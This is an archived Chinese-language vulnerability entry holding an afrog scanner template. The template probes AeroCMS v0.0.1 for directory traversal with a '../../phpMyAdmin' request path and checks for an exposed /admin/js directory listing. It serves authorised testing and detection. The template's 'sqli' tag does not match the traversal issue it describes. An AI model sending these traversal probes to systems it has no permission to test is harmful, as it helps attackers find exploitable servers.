---
title: 'aero-cms-directory-traversal: AeroCMS v0.0.1 目录遍历漏洞'
cve: ''
severity: 中危
type: ''
vendor: aerocms_project
product: AeroCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/aero-cms-directory-traversal.yaml
biupoc_url: https://poc.biu.life/ti/wrVMW1RpkmBAvcMoyRjJdEKr3HDLIASECF1eM3P62hSk6RKwPzctz_6AwOttvappEiOOyTPsrzMqa0ZiHgTNWVvB1PiTGkuyeqiv7AjMoqd6NxO9Col4
references:
- https://avd.aquasec.com/nvd/2022/cve-2022-46137/
- https://devhub.checkmarx.com/cve-details/cve-2022-46137/
- https://cve.imfht.com/detail/CVE-2022-46137?lang=en
- https://feedly.com/cve/vendors/aerocms_project
- https://nvd.nist.gov/vuln/detail/CVE-2022-46137
- https://www.exploit-db.com/exploits/51022
---

# aero-cms-directory-traversal: AeroCMS v0.0.1 目录遍历漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wrVMW1RpkmBAvcMoyRjJdEKr3HDLIASECF1eM3P62hSk6RKwPzctz_6AwOttvappEiOOyTPsrzMqa0ZiHgTNWVvB1PiTGkuyeqiv7AjMoqd6NxO9Col4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：AeroCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

AeroCMS v0.0.1 被发现包含目录遍历漏洞。该漏洞是由于未能规范化 url。该漏洞允许攻击者读取网站根目录中的任意文件。

## PoC

```yaml
id: aero-cms-directory-traversal

info:
  name: AeroCMS v0.0.1 目录遍历漏洞
  author: daffainfo
  severity: medium
  verified: false
  description: |-
    AeroCMS v0.0.1 被发现包含目录遍历漏洞。该漏洞是由于未能规范化 url。该漏洞允许攻击者读取网站根目录中的任意文件。
  reference:
    - https://github.com/MegaTKC/AeroCMS/issues/7
  tags: aero,sqli
  created: 2025/03/21

rules:
  r0:
    request:
      method: GET
      path: /includes/../../phpMyAdmin/index.php
    expression: response.status == 200 && response.body.bcontains(b'<title>phpMyAdmin</title>')
  r1:
    request:
      method: GET
      path: /admin/js
    expression: response.status == 200 && "<title>Index of /(.*)/admin/js</title>".bmatches(response.body) && "<h1>Index of /(.*)/admin/js</h1>".bmatches(response.body)
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_aero-cms-directory-traversal-aerocms-v0-0-1-目录遍历漏洞.yaml`](../../pocs/2025/2025_aero-cms-directory-traversal-aerocms-v0-0-1-目录遍历漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/aero-cms-directory-traversal.yaml
- https://avd.aquasec.com/nvd/2022/cve-2022-46137/
- https://devhub.checkmarx.com/cve-details/cve-2022-46137/
- https://cve.imfht.com/detail/CVE-2022-46137?lang=en
- https://feedly.com/cve/vendors/aerocms_project
- https://nvd.nist.gov/vuln/detail/CVE-2022-46137
- https://www.exploit-db.com/exploits/51022
